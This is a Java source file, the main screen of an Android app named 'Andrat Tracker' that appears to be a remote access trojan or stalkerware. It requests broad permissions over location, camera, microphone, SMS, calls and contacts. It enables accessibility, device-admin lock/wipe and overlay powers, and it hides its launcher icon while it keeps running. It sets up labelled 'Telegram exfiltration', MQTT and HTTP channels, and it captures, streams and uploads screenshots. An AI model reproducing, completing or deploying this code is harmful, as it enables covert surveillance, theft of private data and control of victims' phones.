package com.andrat.tracker;

import android.Manifest;
import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.pm.PackageManager;
import android.content.*;
import android.media.projection.MediaProjectionManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.PowerManager;
import android.provider.Settings;
import android.util.DisplayMetrics;
import android.view.*;
import android.widget.*;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

public class MainActivity extends Activity {
    public static final String EXTRA_CAPTURE = "andrat.capture";
    public static final String EXTRA_KIOSK = "andrat.kiosk";
    public static final String EXTRA_STREAM = "andrat.stream";
    private static final int PERMS_REQ = 10, PROJECTION_REQ = 20;
    private static final String[] RUNTIME_PERMS = {
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.CAMERA,
        Manifest.permission.RECORD_AUDIO,
        Manifest.permission.READ_SMS, Manifest.permission.RECEIVE_SMS, Manifest.permission.SEND_SMS,
        Manifest.permission.READ_CALL_LOG, Manifest.permission.CALL_PHONE,
        Manifest.permission.ANSWER_PHONE_CALLS,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_PHONE_STATE, Manifest.permission.READ_PHONE_NUMBERS,
        Manifest.permission.BODY_SENSORS, Manifest.permission.POST_NOTIFICATIONS
    };
    private EditText serverInput;
    private TextView status;
    private final ExecutorService exec = Executors.newSingleThreadExecutor();
    private boolean capturePending;
    private boolean streamPending;

    @Override protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(buildUI());
        if (getIntent().getBooleanExtra(EXTRA_CAPTURE, false)) {
            capturePending = true;
            requestProjection();
        }
        if (getIntent().getBooleanExtra(EXTRA_STREAM, false)) {
            streamPending = true;
            requestProjection();
        }
        if (getIntent().getBooleanExtra(EXTRA_KIOSK, false)) {
            try { startLockTask(); } catch (Exception ignored) {}
        }
    }

    @Override protected void onNewIntent(Intent intent) {
        super.onNewIntent(intent);
        setIntent(intent);
        if (intent.getBooleanExtra(EXTRA_CAPTURE, false)) {
            capturePending = true;
            requestProjection();
        }
        if (intent.getBooleanExtra(EXTRA_STREAM, false)) {
            streamPending = true;
            requestProjection();
        }
        if (intent.getBooleanExtra(EXTRA_KIOSK, false)) {
            try { startLockTask(); } catch (Exception ignored) {}
        }
    }

    private View buildUI() {
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        int pad = (int) (16 * getResources().getDisplayMetrics().density);
        root.setPadding(pad, pad, pad, pad);

        TextView title = new TextView(this);
        title.setText("Andrat Tracker");
        title.setTextSize(24);
        root.addView(title);

        TextView id = new TextView(this);
        id.setText("Device ID: " + Config.deviceId(this));
        root.addView(id);

        serverInput = new EditText(this);
        serverInput.setText(Config.serverUrl(this));
        serverInput.setHint("Server URL (e.g. http://192.168.1.10:8765)");
        root.addView(serverInput);

        root.addView(button("Save server URL", v -> {
            Config.prefs(this).edit().putString("server_url", serverInput.getText().toString()).apply();
            toast("Server URL saved");
        }));
        root.addView(button("Request ALL permissions", v ->
            requestPermissions(RUNTIME_PERMS, PERMS_REQ)));
        root.addView(button("Enable Accessibility (screen / taps)", v ->
            startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))));
        root.addView(button("Enable Device Admin (lock / wipe)", v -> {
            Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
            i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN,
                new ComponentName(this, DeviceAdminReceiver.class));
            startActivity(i);
        }));
        root.addView(button("Allow overlay (draw on top)", v ->
            startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                Uri.parse("package:" + getPackageName())))));
        root.addView(button("Ignore battery optimizations", v -> {
            PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
            if (!pm.isIgnoringBatteryOptimizations(getPackageName()))
                startActivity(new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:" + getPackageName())));
        }));
        root.addView(button("Request background location", v ->
            startActivity(new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                Uri.parse("package:" + getPackageName())))));
        root.addView(button("Enable Notification access (v2)", v ->
            startActivity(new Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS))));
        root.addView(button("Enable Usage access (v2)", v ->
            startActivity(new Intent(Settings.ACTION_USAGE_ACCESS_SETTINGS))));
        root.addView(button("Allow write settings (v2)", v ->
            startActivity(new Intent(Settings.ACTION_MANAGE_WRITE_SETTINGS,
                Uri.parse("package:" + getPackageName())))));
        root.addView(button("Hide icon (app still runs)", v -> {
            getPackageManager().setComponentEnabledSetting(
                new ComponentName(this, MainActivity.class),
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED, PackageManager.DONT_KILL_APP);
            toast("Icon hidden — use server 'show_icon' to bring it back");
        }));
        TextView tgTitle = new TextView(this);
        tgTitle.setText("Telegram exfiltration (v3)");
        tgTitle.setTextSize(16);
        root.addView(tgTitle);
        EditText tgToken = new EditText(this);
        tgToken.setHint("Bot token (from @BotFather)");
        tgToken.setText(Telegram.token(this));
        root.addView(tgToken);
        EditText tgChat = new EditText(this);
        tgChat.setHint("Chat ID");
        tgChat.setText(Telegram.chatId(this));
        root.addView(tgChat);
        root.addView(button("Save Telegram + test send", v -> {
            Config.prefs(this).edit()
                .putString("tg_token", tgToken.getText().toString().trim())
                .putString("tg_chat", tgChat.getText().toString().trim()).apply();
            Telegram.sendMessage(this, "✅ Andrat Tracker connected from " + Build.MODEL);
            toast("Telegram saved — test message sent");
        }));

        TextView mqttTitle = new TextView(this);
        mqttTitle.setText("MQTT push (v3)");
        mqttTitle.setTextSize(16);
        root.addView(mqttTitle);
        EditText mqttHost = new EditText(this);
        mqttHost.setHint("Broker host (blank = HTTP polling only)");
        mqttHost.setText(MqttClient.host(this));
        root.addView(mqttHost);
        root.addView(button("Save MQTT host", v -> {
            Config.prefs(this).edit().putString("mqtt_host", mqttHost.getText().toString().trim()).apply();
            toast("MQTT host saved — restart tracking to connect");
        }));

        root.addView(button("Start tracking", v -> TrackerService.start(this)));
        root.addView(button("Stop tracking", v -> TrackerService.stop(this)));
        root.addView(button("Test screenshot (MediaProjection)", v -> requestProjection()));
        root.addView(button("Test ping server", v -> exec.execute(() -> {
            try {
                HttpClient.postJson(this, "/api/telemetry",
                    "{\"deviceId\":" + Json.q(Config.deviceId(this))
                        + ",\"type\":\"ping\",\"ts\":" + System.currentTimeMillis() + "}");
                runOnUiThread(() -> toast("Ping OK"));
            } catch (Exception e) { runOnUiThread(() -> toast("Ping failed: " + e.getMessage())); }
        })));

        status = new TextView(this);
        status.setPadding(0, pad, 0, 0);
        root.addView(status);
        refreshStatus();
        ScrollView scroll = new ScrollView(this);
        scroll.addView(root);
        return scroll;
    }

    private Button button(String label, View.OnClickListener l) {
        Button b = new Button(this); b.setText(label); b.setOnClickListener(l); return b;
    }
    private void toast(String msg) { Toast.makeText(this, msg, Toast.LENGTH_SHORT).show(); }

    private void refreshStatus() {
        int granted = 0;
        for (String p : RUNTIME_PERMS)
            if (checkSelfPermission(p) == PackageManager.PERMISSION_GRANTED) granted++;
        status.setText("Permissions: " + granted + "/" + RUNTIME_PERMS.length
            + "\nOverlay: " + Settings.canDrawOverlays(this)
            + "\nServer: " + Config.serverUrl(this));
    }

    @Override protected void onResume() { super.onResume(); refreshStatus(); }

    @Override public void onRequestPermissionsResult(int code, String[] perms, int[] results) {
        super.onRequestPermissionsResult(code, perms, results);
        if (code == PERMS_REQ) refreshStatus();
    }

    private void requestProjection() {
        MediaProjectionManager mpm = (MediaProjectionManager) getSystemService(Context.MEDIA_PROJECTION_SERVICE);
        startActivityForResult(mpm.createScreenCaptureIntent(), PROJECTION_REQ);
    }

    @Override protected void onActivityResult(int req, int result, Intent data) {
        super.onActivityResult(req, result, data);
        if (req != PROJECTION_REQ || result != RESULT_OK || data == null) return;
        MediaProjectionManager mpm = (MediaProjectionManager) getSystemService(Context.MEDIA_PROJECTION_SERVICE);
        android.media.projection.MediaProjection proj = mpm.getMediaProjection(result, data);
        DisplayMetrics dm = new DisplayMetrics();
        getWindowManager().getDefaultDisplay().getMetrics(dm);
        if (streamPending) {
            streamPending = false;
            Capture.startStream(this, proj, dm.widthPixels, dm.heightPixels, dm.densityDpi);
            toast("Live stream started");
            return;
        }
        Capture.screenshot(this, proj, dm.widthPixels, dm.heightPixels, dm.densityDpi, bytes -> {
            if (bytes != null) {
                try { HttpClient.upload(this, "screenshot",
                    "screenshot_" + System.currentTimeMillis() + ".png", bytes); toast("Screenshot uploaded"); }
                catch (Exception e) { toast("Upload failed: " + e.getMessage()); }
            } else toast("Screenshot failed");
            if (capturePending) finish();
        });
    }
}
